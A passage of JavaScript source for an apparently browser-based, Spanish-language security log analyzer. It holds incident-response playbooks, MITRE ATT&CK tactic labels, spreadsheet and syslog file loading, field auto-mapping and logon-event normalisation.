  'Acceso a recurso administrativo': { imp: 'Movimiento lateral con acceso administrativo a otros equipos.', i: 'confirmar qué cuenta y origen accedieron y qué archivos se copiaron o ejecutaron.', c: 'restringir el acceso administrativo por red y aislar el origen si no está autorizado.', r: 'revisar la reutilización de credenciales de administrador.' },
  'Transferencia grande de salida': { imp: 'Posible fuga de datos hacia un destino externo.', i: 'identificar el destino, el proceso y el contenido enviado.', c: 'bloquear el destino si no está autorizado.', r: 'revisar los controles de salida de datos y los límites de transferencia.' },
  'Fuerza bruta': { imp: 'Compromiso de cuentas y acceso no autorizado a sistemas.', i: 'revisar intentos por origen y cuenta, y confirmar si hubo inicio exitoso.', c: 'bloquear o limitar el origen y forzar cambio de contraseña en las cuentas afectadas.', r: 'aplicar bloqueo tras intentos fallidos y MFA.' },
  'Inicio sospechoso': { imp: 'Uso no autorizado de una cuenta legítima.', i: 'confirmar con el usuario o su gerente si el acceso fue legítimo y revisar la actividad de la sesión.', c: 'suspender la sesión si no se confirma y cambiar la contraseña.', r: 'definir alertas de acceso fuera de horario y ubicaciones inusuales.' },
  'Escalamiento': { imp: 'Control ampliado del entorno por una cuenta no autorizada.', i: 'verificar si cada cambio de privilegios tiene ticket de cambio aprobado.', c: 'revertir privilegios no justificados.', r: 'restringir la administración a cuentas dedicadas y auditar grupos privilegiados.' },
  'Comandos y procesos': { imp: 'Ejecución de código, persistencia o robo de información en el equipo.', i: 'analizar la línea de comando completa, el proceso padre y los archivos asociados.', c: 'aislar el equipo si la ejecución se confirma como maliciosa.', r: 'aplicar control de aplicaciones y monitoreo de PowerShell.' },
  'Movimiento lateral': { imp: 'Propagación del incidente a otros sistemas de la red.', i: 'validar si el usuario administra esos equipos y revisar el origen de la primera sesión.', c: 'aislar los equipos afectados y restringir las cuentas usadas.', r: 'segmentar la red y limitar el acceso administrativo entre equipos.' },
  'Otras anomalías': { imp: 'Automatización no documentada o actividad no autorizada.', i: 'revisar qué acciones se realizaron en la hora señalada.', c: 'confirmar con el responsable del proceso o usuario.', r: 'documentar procesos automáticos y definir líneas base de comportamiento.' }
};
const PLAYBOOK = {
  'Fuerza bruta': ['Confirmar si el origen es legítimo', 'Bloquear o limitar la IP en firewall/VPN', 'Forzar cambio de contraseña en cuentas afectadas', 'Revisar sesiones exitosas posteriores al ataque', 'Validar bloqueo de cuenta y MFA'],
  'Inicio sospechoso': ['Confirmar con el usuario la sesión', 'Revisar IP de origen y ubicación', 'Revocar sesiones activas', 'Cambiar contraseña', 'Revisar actividad realizada durante la sesión'],
  'Escalamiento': ['Verificar ticket de cambio aprobado', 'Revertir membresías no autorizadas', 'Revisar actividad de la cuenta después del cambio', 'Auditar grupos privilegiados'],
  'Comandos y procesos': ['Aislar el equipo', 'Capturar el proceso padre y los archivos asociados', 'Decodificar o analizar la línea de comando', 'Buscar persistencia (tareas programadas, claves Run)', 'Restablecer credenciales expuestas'],
  'Movimiento lateral': ['Validar si la administración es legítima', 'Aislar los equipos afectados', 'Restringir las cuentas usadas', 'Revisar reutilización de credenciales'],
  'Otras anomalías': ['Confirmar si es un proceso programado', 'Revisar acciones de la hora señalada', 'Documentar como falso positivo si aplica']
};
// Tácticas de ATT&CK Enterprise v20.1 en orden de la cadena. Stealth y Defense Impairment sustituyen a Defense Evasion desde v18.
const TACTICAS = ['Reconnaissance', 'Resource Development', 'Initial Access', 'Execution', 'Persistence', 'Privilege Escalation', 'Stealth', 'Defense Impairment', 'Credential Access', 'Discovery', 'Lateral Movement', 'Collection', 'Command and Control', 'Exfiltration', 'Impact', 'Other'];
const TAC_EN = {
  'Reconnaissance': 'Reconnaissance', 'Resource Development': 'Resource development', 'Initial Access': 'Initial access',
  'Execution': 'Execution', 'Persistence': 'Persistence', 'Privilege Escalation': 'Privilege escalation',
  'Stealth': 'Stealth', 'Defense Impairment': 'Defense impairment', 'Credential Access': 'Credential access',
  'Discovery': 'Discovery', 'Lateral Movement': 'Lateral movement', 'Collection': 'Collection',
  'Command and Control': 'Command and control', 'Exfiltration': 'Exfiltration', 'Impact': 'Impact', 'Other': 'Other'
};
function tacPlain(t, fb) { const v = isUiEn() ? TAC_EN[t] : TAC_PLAIN[t]; return v || (fb === undefined ? t : fb); }
const TAC_PLAIN = {
  'Reconnaissance': 'Reconocimiento externo', 'Resource Development': 'Desarrollo de recursos', 'Initial Access': 'Entrada inicial',
  'Execution': 'Ejecución', 'Persistence': 'Persistencia', 'Privilege Escalation': 'Escalada de privilegios',
  'Stealth': 'Sigilo', 'Defense Impairment': 'Deterioro de defensas', 'Credential Access': 'Robo de credenciales',
  'Discovery': 'Descubrimiento', 'Lateral Movement': 'Movimiento lateral', 'Collection': 'Recopilación de datos',
  'Command and Control': 'Conexión con el atacante', 'Exfiltration': 'Exfiltración', 'Impact': 'Impacto', 'Other': 'Otras anomalías'
};
const TAC_ORDER = Object.fromEntries(TACTICAS.map((t, i) => [t, i]));
const RECS = [
  'Forzar cambio de contraseña y revisar MFA en cuentas con hallazgos Alto o Crítico.',
  'Verificar en el sistema de cambios si las elevaciones de privilegios fueron autorizadas.',
  'Revisar los equipos involucrados con EDR y buscar persistencia adicional.',
  'Limitar el acceso remoto y administrativo desde orígenes no esperados.',
  'Preservar los logs originales como evidencia antes de cualquier remediación.',
  'Documentar exclusiones para reducir falsos positivos recurrentes.'
];
const SEV = { 'Crítico': 4, 'Alto': 3, 'Medio': 2, 'Bajo': 1 };
const W = { 'Crítico': 10, 'Alto': 6, 'Medio': 3, 'Bajo': 1 };
const COL = { 'Crítico': '#f43f5e', 'Alto': '#f97316', 'Medio': '#eab308', 'Bajo': '#22c55e' };
const TINT = { 'Crítico': 'rgba(244,63,94,.14)', 'Alto': 'rgba(249,115,22,.12)', 'Medio': 'rgba(234,179,8,.10)', 'Bajo': 'rgba(34,197,94,.08)' };
const CERRADOS = ['Cerrado', 'Falso positivo'];
const ESTADOS = ['Nuevo', 'En investigación', 'Confirmado', 'Falso positivo', 'Cerrado'];

/* ---------- estado ---------- */
let RAW = [], HEADERS = [], EVT = [], ACTIVE = [], TIMED = [], FINDINGS = [], INCIDENTS = [], map = {};
let FLAG = Object.create(null), RISK = Object.create(null), IOC = {}, IOC_COUNTS = {};
let TRI = {}, PB = {}, NOTES = { inc: {}, ev: {}, sb: {} }, MARKS = {}, CONT = {};
const CONT_ACC = ['Aislar equipo', 'Deshabilitar cuenta', 'Restablecer contraseña', 'Revocar sesiones', 'Bloquear IP', 'Otra acción'];
let analyzed = false, analyzing = false;
let charts = [], chTrend = null;
let chatMsgs = [];
let EXPL = [], expState = { page: 0, sortKey: 'ts', dir: 1, pageSize: 50 };
let incFilter = { sev: '', status: '', q: '', limit: 12 };
let triFilter = { status: '', sev: '', q: '', limit: 100 };
let triChecked = new Set();
let iocState = { q: '', defang: false, external: false };
let mTac = null, entType = '';
let srcName = '', srcLabelBase = '', WB = null, SHEETS = [], FILE_HASH = null, FILE_SIZE = 0, DS_KEY = '';
let iaResumen = null, iaUsada = false;
let aiKey = '', aiProvider = 'local', aiKeys = {}, aiModels = {};
let ALLOW = { users: [], ips: [], hosts: [] };
let ACTIVOS = { hosts: [], users: [] };
let RELEVO = {}, CAMBIOS = [], FICHAS = {}, FICHAS_TXT = '', LISTAS = null, LISTAS_TXT = '';
let dirty = new Set();
let SB = { ds: null, incKey: null, inc: null, g: null, zoom: 1, px: 0, py: 0, pos: {}, sel: null, evt: null, edge: null, listFilter: null, filt: 'todos', drag: null, pan: null, moved: false };
let saveTriageTimer = null, saveNotesTimer = null;

const TABS = [
  { key: 'inicio', icon: '🏠', label: 'Inicio' },
  { key: 'analiza', icon: '🧪', label: 'Analizador previo' },
  { key: 'sandbox', icon: '🧫', label: 'Sandbox de comandos' },
  { key: 'fw', icon: '🧱', label: 'Brechas de firewall' },
  { key: 'dash', icon: '📊', label: 'Dashboard' },
  { key: 'inc', icon: '🧩', label: 'Incidentes' },
  { key: 'grafo', icon: '🕸️', label: 'Correlación' },
  { key: 'explo', icon: '🔎', label: 'Explorador' },
  { key: 'ent', icon: '🎯', label: 'Riesgo por entidad' },
  { key: 'mitre', icon: '🛡️', label: 'MITRE ATT&CK' },
  { key: 'ioc', icon: '🧬', label: 'IoC' },
  { key: 'triage', icon: '📋', label: 'Triage' },
  { key: 'rep', icon: '📄', label: 'Informe' },
  { key: 'ia', icon: '🤖', label: 'Asistente IA' },
  { key: 'ajustes', icon: '⚙️', label: 'Ajustes' }
];
/* Color de cada sección: identifica la pestaña en el menú y en la portada. */
const TAB_ACC = { inicio: '#22d3ee', analiza: '#10b981', sandbox: '#f59e0b', fw: '#f43f5e', dash: '#60a5fa', inc: '#fb923c', grafo: '#a78bfa', explo: '#2dd4bf', ent: '#f472b6', mitre: '#818cf8', ioc: '#34d399', triage: '#fbbf24', rep: '#94a3b8', ia: '#c084fc', ajustes: '#64748b' };
const TITLES = Object.fromEntries(TABS.map((t) => [t.key, t.key === 'ia' ? 'Asistente IA' : t.label]));

/* ---------- navegación ---------- */
function buildNav() {
  $('nav').innerHTML = TABS.map((t, i) => `${t.key === 'ajustes' || t.key === 'dash' ? '<hr>' : ''}
    <button type="button" role="tab" id="tab-${t.key}" data-style="--acc:${TAB_ACC[t.key] || '#22d3ee'}" aria-controls="t-${t.key}" aria-selected="${i === 0}" tabindex="${i === 0 ? 0 : -1}" data-tab="${t.key}">
      <span class="ic" aria-hidden="true">${t.icon}</span><span>${esc(t.label)}</span>
    </button>`).join('');
  $$('#nav button').forEach((b) => { b.onclick = () => showTab(b.dataset.tab); });
  $('nav').addEventListener('keydown', (e) => {
    if (!['ArrowDown', 'ArrowUp', 'Home', 'End'].includes(e.key)) return;
    const list = $$('#nav button'); const i = list.indexOf(document.activeElement);
    if (i < 0) return;
    e.preventDefault();
    let n = e.key === 'Home' ? 0 : e.key === 'End' ? list.length - 1 : (i + (e.key === 'ArrowDown' ? 1 : -1) + list.length) % list.length;
    list[n].focus(); list[n].click();
  });
}
function currentTab() {
  const sec = $$('.tab').find((s) => !s.hidden);
  return sec ? sec.id.replace(/^t-/, '') : 'inicio';
}
function showTab(t) {
  if (!TABS.some((x) => x.key === t)) return;
  if (!analyzed && !['inicio', 'ia', 'ajustes', 'analiza', 'sandbox', 'fw'].includes(t)) { toast('Primero carga un archivo o usa la demo.', 'warn'); return; }
  const meta = TABS.find((x) => x.key === t);
  $$('#nav button').forEach((b) => {
    const on = b.dataset.tab === t;
    b.classList.toggle('on', on);
    b.setAttribute('aria-selected', on ? 'true' : 'false');
    b.tabIndex = on ? 0 : -1;
  });
  $$('.tab').forEach((s) => { s.hidden = s.id !== 't-' + t; });
  $('title').textContent = tr(TITLES[t] || meta.label);
  if (document.body.classList.contains('nav-open')) closeNav();
  try { if (location.hash !== '#' + t) history.replaceState(null, '', '#' + t); } catch (_) {}
  if (t !== 'mitre' && SB.play && SB.play.playing) sbPausePlay();
  renderTab(t);
  window.scrollTo({ top: 0, behavior: 'auto' });
}
function markDirty(...keys) {
  if (!keys.length) keys = TABS.map((t) => t.key);
  keys.forEach((k) => dirty.add(k));
}
function renderTab(t) {
  if (t === 'inicio') { renderGuia(); return; }
  if (t === 'ajustes') { renderCalidad(); renderMapping(); renderAllow(); renderStorage(); renderDeps(); renderExtras(); return; }
  if (t === 'ia') { updateAiChars(); return; }
  if (['analiza', 'sandbox', 'fw'].includes(t)) { if (window.SOC_HERR_UI) window.SOC_HERR_UI.render(t); return; }
  if (!analyzed) return;
  if (!dirty.has(t) && t !== 'explo') return;
  switch (t) {
    case 'dash': renderDash(); break;
    case 'inc': renderIncidentes(); break;
    case 'grafo': renderGraph(); break;
    case 'explo': renderExplorer(); break;
    case 'ent': renderEntities(); break;
    case 'mitre': renderMitre(); break;
    case 'ioc': renderIoc(); break;
    case 'triage': renderTriage(); break;
    case 'rep': renderReport(); break;
  }
  dirty.delete(t);
}
function closeNav() {
  document.body.classList.remove('nav-open');
  const b = $('btnMenu'); if (b) b.setAttribute('aria-expanded', 'false');
  $('scrim').style.display = 'none';
}
function openNav() {
  document.body.classList.add('nav-open');
  $('btnMenu').setAttribute('aria-expanded', 'true');
  $('scrim').style.display = 'block';
}

/* ---------- tema ---------- */
function setTheme(theme, persist = true) {
  const light = theme === 'light';
  document.body.classList.toggle('light', light);
  const b = $('btnTheme');
  if (b) { b.textContent = light ? '🌙' : '☀️'; b.setAttribute('aria-label', light ? 'Cambiar a tema oscuro' : 'Cambiar a tema claro'); b.title = b.getAttribute('aria-label'); }
  const m = document.querySelector('meta[name="theme-color"]'); if (m) m.content = light ? '#eef3f9' : '#070c17';
  if (persist) lsSet('theme', light ? 'light' : 'dark');
  if (analyzed) { markDirty('dash'); if (currentTab() === 'dash') renderDash(); }
}

/* ---------- carga y normalización de archivos ---------- */
function libStatus() {
  return {
    xlsx: typeof XLSX !== 'undefined',
    chart: typeof Chart !== 'undefined',
    pdf: !!(window.jspdf && window.jspdf.jsPDF)
  };
}
function checkLibs() {
  const s = libStatus(); const miss = [];
  if (!s.xlsx) miss.push('XLSX (lectura de Excel)');
  if (!s.chart) miss.push('Chart.js (gráficas)');
  if (!s.pdf) miss.push('jsPDF (exportar PDF)');
  const el = $('libWarn');
  if (!miss.length) { el.hidden = true; el.textContent = ''; return; }
  el.hidden = false;
  el.textContent = `No se pudieron cargar: ${miss.join(', ')}. Qué hacer: (1) en el zip de la Release o en el repositorio, la carpeta vendor/ debe estar junto a index.html; (2) si usas el archivo suelto, colócalo dentro de la carpeta del proyecto; (3) revisa tu conexión: la app también intentó jsDelivr; si una red o antivirus bloquea esos dominios, prueba desde otra red.`;
}
function headerHits(row) {
  let hits = 0; const seen = new Set();
  (row || []).forEach((c) => {
    const t = String(c ?? '').trim(); if (!t) return;
    const n = norm(t); if (!n || n.length > 45) return;
    const hit = ALL_KW.some((k) => {
      const w = norm(k);
      return w.length <= 3 ? n === w : n.includes(w);
    });
    if (hit && !seen.has(n)) { seen.add(n); hits++; }
  });
  return hits;
}
function detectHeaderRow(aoa) {
  let best = 0, bestScore = -1;
  const lim = Math.min(20, aoa.length);
  for (let i = 0; i < lim; i++) {
    const hits = headerHits(aoa[i]);
    const nonEmpty = (aoa[i] || []).filter((c) => String(c ?? '').trim()).length;
    const score = hits * 3 + Math.min(2, Math.floor(nonEmpty / 5)) - (nonEmpty < 2 ? 10 : 0);
    if (score > bestScore) { bestScore = score; best = i; }
  }
  return bestScore >= 6 ? best : 0;
}
function uniqueHeaders(row) {
  const seen = new Set(); const out = [];
  (row || []).forEach((c, i) => {
    let h = String(c ?? '').replace(/^\uFEFF/, '').trim();
    if (!h) h = 'Columna ' + (i + 1);
    let key = h, n = 2;
    while (seen.has(key.toLowerCase())) { key = h + ' (' + n++ + ')'; }
    seen.add(key.toLowerCase()); out.push(key);
  });
  return out;
}
// Lee un archivo como libro. Los binarios (xlsx, xls) siguen igual. El texto (CSV, TSV) se decodifica antes:
// UTF-8 si es válido; si no, Windows-1252. Así "sesión" no se convierte en "sesiÃ³n" cuando el CSV no tiene BOM.
function decodificarTexto(buf) {
  try { return new TextDecoder('utf-8', { fatal: true }).decode(buf); }
  catch (_) { return new TextDecoder('windows-1252').decode(buf); }
}
function leerLibro(buf) {
  const b = new Uint8Array(buf, 0, Math.min(4, buf.byteLength));
  const binario = (b[0] === 0x50 && b[1] === 0x4b) || (b[0] === 0xd0 && b[1] === 0xcf);
  if (binario) return XLSX.read(buf, { type: 'array', cellDates: true, dense: true });
  return XLSX.read(decodificarTexto(buf), { type: 'string', cellDates: true, dense: true });
}
function parseWorkbook(wb) {
  DATE1904 = !!(wb && wb.Workbook && wb.Workbook.WBProps && wb.Workbook.WBProps.date1904);
  const rows = []; const sheets = [];
  (wb.SheetNames || []).forEach((name) => {
    const ws = wb.Sheets[name]; if (!ws) return;
    let aoa;
    try { aoa = XLSX.utils.sheet_to_json(ws, { header: 1, raw: true, defval: '', blankrows: true }); }
    catch (e) { return; }
    if (!aoa || !aoa.length) return;
    const hi = detectHeaderRow(aoa);
    const head = uniqueHeaders(aoa[hi]);
    if (!head.length) return;
    let n = 0;
    for (let r = hi + 1; r < aoa.length; r++) {
      const row = aoa[r];
      if (!row || row.every((c) => String(c ?? '').trim() === '')) continue;
      const obj = {};
      head.forEach((h, i) => { const v = row[i]; obj[h] = v == null ? '' : v; });
      obj._sheet = name;
      rows.push(obj); n++;
    }
    sheets.push({ name, rows: n, headerRow: hi + 1, cols: head.length });
  });
  const headers = uniq(rows.flatMap((r) => Object.keys(r)).filter((h) => h !== '_sheet'));
  return { rows, sheets, headers, date1904: DATE1904 };
}
const CANON = { ts:'Timestamp', user:'User', ip:'SourceIP', host:'Host', dept:'Department', eid:'EventID', action:'Action', status:'Status', proc:'Process', logon:'LogonType', dest:'Destination', port:'DestinationPort', tdet:'DetectionTime', tres:'ResponseTime', enc:'TicketEncryptionType', file:'TargetFilename', reg:'RegistryKey', share:'ShareName', bytes:'BytesOut' };
function canonRows(rows){
  if (!rows.length) return rows;
  const hs = Object.keys(rows[0]).filter((h) => h !== '_sheet' && h !== '_archivo');
  const pick = {}, used = new Set();
  Object.entries(FIELDS).forEach(([k, f]) => {
    if (!CANON[k]) return;
    let best = '', score = 0;
    hs.forEach((h) => {
      if (used.has(h)) return;
      if (k === 'ts' && /detect|deteccion|detection|respuesta|response|resol|cierre|closed|alert/i.test(h)) return;
      let sc = 0; const n = norm(h);
      f.kw.forEach((w) => {
        const ww = norm(w); if (!ww) return;
        if (n === ww) sc = Math.max(sc, 5); else if (n.startsWith(ww)) sc = Math.max(sc, 4); else if (n.includes(ww)) sc = Math.max(sc, 3);
      });
      if (sc > score) { score = sc; best = h; }
    });
    if (score >= 3) { pick[k] = best; used.add(best); }
  });
  return rows.map((r) => { const o = { ...r }; Object.entries(pick).forEach(([k, h]) => { o[CANON[k]] = r[h]; }); return o; });
}
async function handleFiles(files) {
  const list = Array.from(files || []).filter(Boolean);
  if (list.length <= 1) return handleFile(list[0]);
  if (!libStatus().xlsx) { toast('La librería XLSX no está disponible. Revisa la conexión a internet.', 'err', 7000); return; }
  showLoading('Leyendo archivos', `${list.length} archivos`);
  await tick(40);
  try {
    const rows = [], sheets = [], hashes = [], names = [];
    let date1904 = false;
    for (const file of list) {
      const buf = await file.arrayBuffer();
      hashes.push((await sha256(buf)) || fnv(file.name + '|' + file.size));
      if (esLogTexto(file.name)) { const lt = analizarLogTexto(file, buf); lt.filas.forEach((r) => { r._archivo = file.name; rows.push(r); }); sheets.push({ name: file.name, rows: lt.filas.length, headerRow: 1, cols: 10 }); names.push(file.name); continue; }
      WB = leerLibro(buf);
      const parsed = parseWorkbook(WB);
      canonRows(parsed.rows).forEach((r) => { r._archivo = file.name; rows.push(r); });
      parsed.sheets.forEach((sh) => sheets.push({ ...sh, name: file.name + ' · ' + sh.name }));
      names.push(file.name);
      date1904 = date1904 || !!parsed.date1904;
      await tick(0);
    }
    hideLoading();
    if (!rows.length) { toast('Los archivos no contienen filas de datos.', 'warn', 6000); return; }
    await loadRows(rows, { name: names.join(' + '), hash: fnv(hashes.join('|')), size: list.reduce((n, f) => n + (f.size || 0), 0), sheets, date1904 });
    toast(`${list.length} archivos combinados: ${fmtN(rows.length)} filas.`, 'ok');
  } catch (err) {
    hideLoading();
    toast('No se pudieron combinar los archivos: ' + (err && err.message ? err.message : err), 'err', 8000);
  }
}
// Logs de texto (syslog / auth.log de Linux y líneas con marca ISO de macOS): se analizan con js/fuentes.js.
function esLogTexto(nombre) { return /\.(log|out|txt)$/i.test(String(nombre || '')); }
function analizarLogTexto(file, buf) {
  const anio = new Date(file.lastModified || Date.now()).getFullYear();
  return window.SOCFUENTES.parsear(decodificarTexto(buf), { anio });
}
async function cargarLogTexto(file, buf, hash) {
  const lt = analizarLogTexto(file, buf);
  if (!lt.filas.length) { toast(L('El archivo no tiene líneas de syslog ni de marca ISO reconocibles.', 'The file has no recognizable syslog or ISO-stamped lines.'), 'warn', 6000); return; }
  if (lt.omitidas) toast(L(`${fmtN(lt.omitidas)} línea(s) sin formato reconocido; no se incluyen.`, `${fmtN(lt.omitidas)} line(s) with no recognized format; not included.`), 'warn', 6000);
  await loadRows(lt.filas, { name: file.name, hash: hash || fnv(file.name + '|' + file.size + '|' + lt.filas.length), size: file.size, sheets: [{ name: file.name, rows: lt.filas.length, headerRow: 1, cols: 10 }], date1904: false });
}
async function handleFile(file) {
  if (!file) return;
  const s = libStatus();
  if (!s.xlsx) { toast('La librería XLSX no está disponible. Revisa la conexión a internet.', 'err', 7000); return; }
  if (file.size > 80 * 1024 * 1024 && !confirm(`El archivo pesa ${fmtBytes(file.size)}. Puede tardar varios minutos y consumir mucha memoria. ¿Continuar?`)) return;
  showLoading('Leyendo archivo', `${file.name} · ${fmtBytes(file.size)}`);
  await tick(40);
  try {
    const buf = await file.arrayBuffer();
    const hash = await sha256(buf);
    if (esLogTexto(file.name)) { hideLoading(); return cargarLogTexto(file, buf, hash); }
    WB = leerLibro(buf);
    const parsed = parseWorkbook(WB);
    hideLoading();
    if (!parsed.rows.length) { toast('El archivo no contiene filas de datos después de los encabezados.', 'warn', 6000); return; }
    if (parsed.rows.length > 250000) toast(`Se cargaron ${fmtN(parsed.rows.length)} filas; el análisis puede tardar.`, 'warn', 6000);
    await loadRows(parsed.rows, {
      name: file.name,
      hash: hash || fnv(file.name + '|' + file.size + '|' + parsed.rows.length),
      size: file.size,
      sheets: parsed.sheets,
      date1904: parsed.date1904
    });
  } catch (err) {
    hideLoading();
    console.error(err);
    toast('No se pudo leer el archivo: ' + (err && err.message ? err.message : err), 'err', 8000);
  }
}
function autoMap() {
  map = {};
  const used = new Set();
  Object.entries(FIELDS).forEach(([k, f]) => {
    let best = '', score = 0;
    HEADERS.forEach((h) => {
      if (used.has(h)) return;
      if (k === 'ts' && /detect|deteccion|detection|respuesta|response|resol|cierre|closed|alert/i.test(h)) return;
      let s = 0;
      const n = norm(h);
      f.kw.forEach((w) => {
        const ww = norm(w);
        if (!ww) return;
        if (n === ww) s = Math.max(s, 5);
        else if (n.startsWith(ww)) s = Math.max(s, 4);
        else if (n.includes(ww)) s = Math.max(s, 3);
      });
      if (s > score) { score = s; best = h; }
    });
    if (score >= 3) { map[k] = best; used.add(best); }
  });
}
function fieldStats(h, limit = 3000) {
  if (!h) return { fill: 0, sample: '' };
  let n = 0, total = 0, sample = '';
  for (let i = 0; i < RAW.length && total < limit; i++, total++) {
    const raw = RAW[i][h];
    const v = String(raw instanceof Date ? fmt(raw) : (raw ?? '')).trim();
    if (v) { n++; if (!sample) sample = v.slice(0, 48); }
  }
  return { fill: total ? Math.round((n / total) * 100) : 0, sample };
}
async function loadRows(rows, meta) {
  rows = window.SOCOP.expandirEventData(rows);
  RAW = rows;
  srcName = meta.name;
  FILE_HASH = meta.hash;
  FILE_SIZE = meta.size || 0;
  SHEETS = meta.sheets || [];
  DATE1904 = !!meta.date1904;
  DS_KEY = 'd' + String(FILE_HASH || fnv(srcName + rows.length)).slice(0, 24);
  clearTimeout(saveTriageTimer); clearTimeout(saveNotesTimer);
  TRI = lsGet('triage:' + DS_KEY, {}) || {};
  auditLoad();
  PB = lsGet('pb:' + DS_KEY, {}) || {};
  CONT = lsGet('cont:' + DS_KEY, {}) || {};
  RELEVO = lsGet('relevo:' + DS_KEY, {}) || {};
  if (!CONT || typeof CONT !== 'object' || Array.isArray(CONT)) CONT = {};
  NOTES = lsGet('notes:' + DS_KEY, { inc: {}, ev: {}, sb: {} }) || { inc: {}, ev: {}, sb: {} };
  if (!TRI || typeof TRI !== 'object' || Array.isArray(TRI)) TRI = {};
  if (!PB || typeof PB !== 'object' || Array.isArray(PB)) PB = {};
  if (!NOTES || typeof NOTES !== 'object' || Array.isArray(NOTES)) NOTES = {};
  if (!NOTES.inc) NOTES.inc = {};
  if (!NOTES.ev) NOTES.ev = {};
  if (!NOTES.sb) NOTES.sb = {};
  MARKS = lsGet('marks:' + DS_KEY, {}) || {};
  if (!MARKS || typeof MARKS !== 'object' || Array.isArray(MARKS)) MARKS = {};
  $('mInc').value = ''; $('gInc').value = '';
  iaResumen = null; iaUsada = false; chatMsgs = [];
  $('chat').innerHTML = '';
  incFilter = { sev: '', status: '', q: '', limit: 12 };
  triFilter = { status: '', sev: '', q: '', limit: 100 };
  triChecked.clear();
  iocState = { q: '', defang: false, external: false };
  expState = { page: 0, sortKey: 'ts', dir: 1, pageSize: 50 };
  entType = ''; mTac = null;
  if ($('incSev')) $('incSev').value = '';
  if ($('incState')) $('incState').value = '';
  if ($('incQ')) $('incQ').value = '';
  if ($('triStatus')) $('triStatus').value = '';
  if ($('triSev')) $('triSev').value = '';
  if ($('triQ')) $('triQ').value = '';
  if ($('iocQ')) $('iocQ').value = '';
  if ($('iocDefang')) $('iocDefang').checked = false;
  if ($('iocExt')) $('iocExt').checked = false;
  if ($('entType')) $('entType').value = '';
  if ($('q')) $('q').value = '';
  if ($('dFrom')) $('dFrom').value = '';
  if ($('dTo')) $('dTo').value = '';
  if ($('sevSel')) $('sevSel').value = '';
  if ($('flagOnly')) $('flagOnly').checked = false;
  if ($('pageSize')) $('pageSize').value = '50';
  HEADERS = uniq(rows.flatMap((r) => Object.keys(r)).filter((h) => h !== '_sheet'));
  srcLabelBase = `${meta.name} · ${fmtN(rows.length)} fila${rows.length === 1 ? '' : 's'}` + (SHEETS.length > 1 ? ` · ${SHEETS.length} hojas` : '');
  autoMap();
  analyzed = false;
  updateSideStats();
  renderMapping();
  $('entidad').value = '';
  renderTab('ajustes');
  await analyze({ goDash: true });
}
function updateSrcLine() {
  $('srcLabel').textContent = srcLabelBase || 'Sin datos cargados';
  const meta = [];
  if (analyzed) {
    const dates = TIMED.length ? `${fmtDay(TIMED[0].ts)} → ${fmtDay(TIMED[TIMED.length - 1].ts)}` : 'sin fechas válidas';
    meta.push(`<span>${fmtN(EVT.length)} eventos · ${dates}</span>`);
    if (FILE_HASH) meta.push(`<span class="hash" title="SHA-256 del archivo">SHA-256 ${esc(String(FILE_HASH).slice(0, 16))}…</span>`);
  }
  $('srcMeta').innerHTML = meta.join('');
}
function updateSideStats() {
  if (!analyzed) {
    $('sideStats').innerHTML = 'Sin datos cargados.<br><span class="privacy-note">Todo se procesa en tu navegador.</span>';
    return;
  }
  const abiertos = INCIDENTS.filter((i) => estadoInc(i) === 'Abierto').length;
  $('sideStats').innerHTML = `<b>${fmtN(INCIDENTS.length)}</b> incidentes · <b>${fmtN(abiertos)}</b> abiertos<br>
    <b>${fmtN(FINDINGS.length)}</b> hallazgos · <b>${fmtN(EVT.length)}</b> eventos<br>
    <span class="privacy-note">${isUiEn() ? 'Source' : 'Fuente'}: ${esc(srcName || 'demo')}</span>`;
}
function calidad() {
  const req = { 'Fecha/hora': map.ts, 'Usuario': map.user, 'IP origen': map.ip, 'Equipo / Activo': map.host || map.dest, 'Event ID': map.eid, 'Acción': map.action, 'Resultado': map.status };
  const faltan = Object.keys(req).filter((k) => !req[k]);
  const sinFecha = EVT.filter((e) => e.aprox).length;
  const sinUsuarioIp = EVT.filter((e) => !e.user && !e.ip).length;
  const vacias = EVT.filter((e) => !e.user && !e.ip && !e.host && !e.dest && !e.action && !e.eid && !e.proc).length;
  const ignorados = EVT.filter((e) => e.ignored).length;
  const flagged = Object.keys(FLAG).length;
  const range = TIMED.length ? { from: TIMED[0].ts, to: TIMED[TIMED.length - 1].ts } : null;
  const fields = {};
  Object.keys(FIELDS).forEach((k) => { fields[k] = fieldStats(map[k], 1200); });
  return {
    faltan, sinFecha, sinUsuarioIp, vacias, ignorados, flagged,
    total: EVT.length, hojas: SHEETS.length || (WB ? WB.SheetNames.length : 1),
    sheets: SHEETS, range, fields
  };
}
function tiempos() {
  const avg = (a) => a.length ? a.reduce((x, y) => x + y, 0) / a.length : null;
  const det = EVT.filter((e) => e.tdet && !e.aprox).map((e) => (e.tdet - e.ts) / 36e5).filter((x) => x >= 0);
  const res = EVT.filter((e) => e.tres && !e.aprox).map((e) => (e.tres - (e.tdet || e.ts)) / 36e5).filter((x) => x >= 0);
  return { mttd: avg(det), mttr: avg(res) };
}
function saveTriageSoon() {
  clearTimeout(saveTriageTimer);
  saveTriageTimer = setTimeout(() => {
    if (!lsSet('triage:' + DS_KEY, TRI)) toast('No se pudo guardar el triage en este navegador (almacenamiento lleno o privado).', 'warn', 6000);
  }, 250);
}
function saveNotesSoon() {
  clearTimeout(saveNotesTimer);
  saveNotesTimer = setTimeout(() => {
    if (!lsSet('notes:' + DS_KEY, NOTES)) toast('No se pudieron guardar las notas en este navegador.', 'warn', 6000);
  }, 350);
}

/* ---------- normalización ---------- */
function normalize(r, i) {
  const g = (k) => map[k] ? String(r[map[k]] ?? '').trim() : '';
  const ts0 = map.ts ? parseDate(r[map.ts]) : null;
  const ts = ts0 || new Date(2000, 0, 1, 0, 0, Math.min(59, i % 60));
  const tdet = map.tdet ? parseDate(r[map.tdet]) : null;
  const tres = map.tres ? parseDate(r[map.tres]) : null;
  const eid = g('eid'), action = g('action'), status = g('status'), proc = g('proc'), logon = g('logon');
  const text = low(status + ' ' + eid + ' ' + action + ' ' + proc);
  const authText = low(action + ' ' + eid).normalize('NFD').replace(/[\u0300-\u036f]/g, '');
  const isFail = /fail|fallo|fallid|denegad|denied|unsuccess|invalid|incorrect|error|4625|4771|4776/.test(text);
  const isOk = !isFail && /success|exito|éxito|acept|accept|4624|4626|4634|4648|login|logon|inicio de sesi|sesion|sign.?in/.test(text);
  const isLogon = /inicio de sesi|inicio de sesión|logon|login|sign.?in|sesion|4624|4626|4648|4776|4771/.test(authText) && !/acceso a objeto|object access|4663|4656|4660/.test(authText);
  return {
    id: i, ts, aprox: !ts0, tdet, tres,
